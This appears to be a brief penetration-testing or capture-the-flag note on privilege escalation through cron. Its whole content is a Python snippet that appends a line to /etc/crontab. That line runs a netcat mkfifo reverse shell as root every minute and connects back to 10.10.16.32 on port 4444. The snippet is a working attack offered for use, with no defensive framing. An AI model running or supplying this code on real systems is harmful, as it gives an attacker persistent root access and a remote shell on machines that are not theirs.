## Goal
* TO have cron job to run something as root

## Use python to add cron job
* if os.py can execute as root, then EoP is done
* `shell = '''`
* `* * * * * root rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc`
* `10.10.16.32 4444 >/tmp/f`
* `'''`
* `f = open( '/etc/crontab' , 'a' )`
* `f.write(shell)`
* `f.close()`